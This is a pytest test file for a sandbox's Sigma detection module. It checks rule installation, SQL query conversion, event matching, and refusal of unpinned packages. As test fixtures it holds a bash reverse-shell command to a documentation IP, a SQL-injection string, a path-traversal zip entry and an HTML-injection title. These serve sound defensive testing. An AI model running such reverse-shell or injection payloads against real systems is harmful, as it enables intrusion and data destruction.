import io
import zipfile

import pytest

from yemu.core import isolate, procmon, sigma

pytest.importorskip("sigma.backends.sqlite")

WHOAMI = """
title: Whoami Privilege Listing
id: 11111111-1111-4111-8111-111111111111
author: Test Author
status: test
level: high
references: [https://example.com/whoami]
logsource: {category: process_creation, product: windows}
detection:
  selection:
    Image|endswith: '\\whoami.exe'
    CommandLine|contains: '/priv'
  condition: selection
"""
STARTUP = """
title: Script In The Startup Folder
id: 22222222-2222-4222-8222-222222222222
author: Someone Else
level: medium
logsource: {category: file_event, product: windows}
detection:
  selection:
    TargetFilename|contains: '\\Start Menu\\Programs\\Startup\\'
    TargetFilename|endswith: '.vbs'
  condition: selection
"""
LINUX_REVSHELL = """
title: Bash Reverse Shell
id: 33333333-3333-4333-8333-333333333333
author: Linux Author
level: critical
logsource: {category: process_creation, product: linux}
detection:
  selection:
    CommandLine|contains: '/dev/tcp/'
  filter:
    ParentImage|endswith: '/sshd'
  condition: selection and not filter
"""
UNUSABLE = """
title: Okta Login
id: 44444444-4444-4444-8444-444444444444
logsource: {product: okta, service: okta}
detection:
  selection: {eventType: user.session.start}
  condition: selection
"""
CORRELATION = """
title: Many Whoami
correlation: {type: event_count, rules: [11111111-1111-4111-8111-111111111111], group-by: [User],
  timespan: 1h, condition: {gte: 5}}
"""


def package(*rules):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for i, rule in enumerate(rules):
            z.writestr(f"rules/r{i}.yml", rule)
        z.writestr("version.txt", "test")
        z.writestr("../escape.yml", WHOAMI)
    return buf.getvalue()


WIN_EVENTS = [
    {"type": "process", "action": "execute", "pid": 10, "ppid": 1, "path": r"C:\Users\u\s.exe", "cmdline": "s.exe"},
    {"type": "process", "action": "execute", "pid": 11, "ppid": 10, "path": r"C:\Windows\System32\whoami.exe",
     "cmdline": "whoami /priv"},
    {"type": "file", "action": "write", "pid": 10, "created": True,
     "path": r"C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.vbs"},
    {"type": "process", "action": "execute", "pid": 12, "ppid": 10, "path": "whoami.exe", "cmdline": "whoami /priv",
     "result": "failed"},
]  # fmt: skip


def test_a_package_is_converted_once_into_queries():
    status = sigma.install(package(WHOAMI, STARTUP, LINUX_REVSHELL, UNUSABLE, CORRELATION, "not: [yaml"))
    assert status["rules"] == 3 and status["failed"] == 2  # the broken YAML, the correlation (its rule is elsewhere)
    assert sigma.status() == status
    queries = sigma.load_queries()
    assert {q["title"] for q in queries} == {"Whoami Privilege Listing", "Script In The Startup Folder",
                                             "Bash Reverse Shell"}  # fmt: skip
    assert all(q["query"].startswith("SELECT") for q in queries)


def test_windows_events_match_by_rule_with_name_and_author():
    sigma.install(package(WHOAMI, STARTUP, LINUX_REVSHELL))
    matches = sigma.evaluate(sigma.load_queries(), sigma.tables(WIN_EVENTS, windows=True))
    assert [(m["title"], m["author"], m["level"], m["count"]) for m in matches] == [
        ("Whoami Privilege Listing", "Test Author", "high", 1),
        ("Script In The Startup Folder", "Someone Else", "medium", 1),
    ]
    assert matches[0]["example"]["ParentImage"] == r"C:\Users\u\s.exe"
    assert matches[0]["references"] == ["https://example.com/whoami"]
    benign = [{"type": "process", "action": "execute", "pid": 5, "path": r"C:\Windows\notepad.exe", "cmdline": "x"}]
    assert sigma.evaluate(sigma.load_queries(), sigma.tables(benign, windows=True)) == []


def test_linux_rules_see_linux_events_only_and_missing_fields_are_empty():
    sigma.install(package(WHOAMI, LINUX_REVSHELL))
    events = [
        {"type": "process", "action": "execute", "pid": 1, "path": "/usr/sbin/sshd", "cmdline": "sshd"},
        {"type": "process", "action": "execute", "pid": 2, "ppid": 1, "path": "/bin/bash",
         "cmdline": "bash -c 'cat /dev/tcp/1.2.3.4/80'"},
        {"type": "process", "action": "execute", "pid": 3, "ppid": 9, "path": "/bin/bash",
         "cmdline": "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"},
    ]  # fmt: skip
    matches = sigma.evaluate(sigma.load_queries(), sigma.tables(events, windows=False))
    assert [(m["title"], m["count"]) for m in matches] == [("Bash Reverse Shell", 1)]  # sshd's child is filtered
    queries = [{"product": "linux", "category": "process_creation", "title": "t", "query":
                "SELECT * FROM logs WHERE NeverSeen IS NULL AND CommandLine LIKE '%/dev/tcp/%'"}]  # fmt: skip
    assert sigma.evaluate(queries, sigma.tables(events, windows=False))[0]["count"] == 2


def test_hostile_values_stay_data():
    sigma.install(package(WHOAMI))
    hostile = "whoami /priv'); DROP TABLE logs; --" + "x" * 5000
    events = [{"type": "process", "action": "execute", "pid": 1, "path": r"C:\a\whoami.exe", "cmdline": hostile}]
    rows = sigma.tables(events, windows=True)
    assert len(rows[("windows", "process_creation")][0]["CommandLine"]) == sigma.MAX_VALUE
    assert sigma.evaluate(sigma.load_queries(), rows)[0]["count"] == 1


def test_the_worker_evaluates_after_it_locks_down():
    sigma.install(package(WHOAMI, STARTUP))
    args = {"path": str(sigma.folder() / sigma.QUERIES), "events": WIN_EVENTS, "windows": True, "fakenet": []}
    matches, lockdown = isolate.run("sigma", args, timeout=120)
    assert {m["title"] for m in matches} == {"Whoami Privilege Listing", "Script In The Startup Folder"}


def test_a_package_that_is_not_the_pinned_one_is_refused(monkeypatch):
    class Response:
        def raise_for_status(self):
            pass

        def iter_content(self, size):
            yield package(WHOAMI)

    import requests

    monkeypatch.setattr(requests, "get", lambda *a, **k: Response())
    with pytest.raises(sigma.SigmaError, match="SHA-256"):
        sigma.update()
    assert sigma.status() is None


@pytest.mark.asyncio
async def test_a_mock_run_shows_the_matches(tmp_path):
    from yemu.core.export import to_html
    from yemu.core.orchestrator import Orchestrator
    from yemu.core.report_model import build_report
    from yemu.core.vm_manager import MockVMManager
    from yemu.storage.db import Database

    notes = []
    status = await sigma.scan({"enabled": True}, [], False, [], None, lambda m, s="INFO": notes.append((m, s)))
    assert status is None and "yemu update sigma" in notes[-1][0]
    always = LINUX_REVSHELL.replace("CommandLine|contains: '/dev/tcp/'", "CommandLine|contains: ''")
    sigma.install(package(always.replace("Bash Reverse Shell", "<b>Every process</b>")))
    sample = tmp_path / "s.sh"
    sample.write_text("echo hi\n", encoding="utf-8")
    db = Database(str(tmp_path / "t.db"))
    await db.connect()
    try:
        aid = await Orchestrator(db, vm_manager=MockVMManager()).run_analysis(str(sample), execution_wait=1)
        report = build_report(await db.get_analysis_details(aid), await db.get_analysis_events(aid))
    finally:
        await db.close()
    assert report["sigma"]["matches"][0]["title"] == "<b>Every process</b>"
    assert report["sigma"]["matches"][0]["author"] == "Linux Author"
    # rated critical, so it counts toward the score, once, with a reason
    assert {"kind": "sigma", "text": "Sigma rules rated high or critical matched: <b>Every process</b>."} in report[
        "findings"
    ]
    html = to_html(report)
    assert "Sigma rules" in html and "&lt;b&gt;Every process" in html and "<b>Every" not in html


def test_registry_values_reach_the_rules_as_sysmon_writes_them():
    rows = [
        '"Time of Day","Process Name","PID","Operation","Path","Result","Detail"\n',
        r'"1:00:00.0 PM","s.exe","5","Process Start","","SUCCESS","Parent PID: 1, Command line: C:\t\s.exe"' + "\n",
        r'"1:00:01.0 PM","s.exe","5","RegSetValue","HKLM\SOFTWARE\A","SUCCESS","Type: REG_DWORD, Length: 4, Data: 1"'
        + "\n",
        r'"1:00:02.0 PM","s.exe","5","RegSetValue","HKCU\Run\B","SUCCESS","Type: REG_SZ, Length: 8, Data: b.exe"'
        + "\n",
        r'"1:00:03.0 PM","s.exe","5","RegSetValue","HKCU\C","SUCCESS","Type: REG_BINARY, Length: 2, Data: 31 01"'
        + "\n",
    ]
    found = sigma.tables(procmon.parse_procmon_csv(rows, r"C:\t\s.exe"), windows=True)
    assert [r["Details"] for r in found["windows", "registry_set"]] == ["DWORD (0x00000001)", "b.exe", "Binary Data"]
    assert found["windows", "registry_event"][0]["Details"] == "DWORD (0x00000001)"


def test_the_installers_list_of_files_is_not_matched():
    path = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Components\AB\CD"
    event = {"type": "registry", "action": "set", "pid": 5, "path": path}
    assert sigma.tables([event], windows=True) == {}
    assert sigma.tables([{**event, "path": r"HKCU\Software\X"}], windows=True)
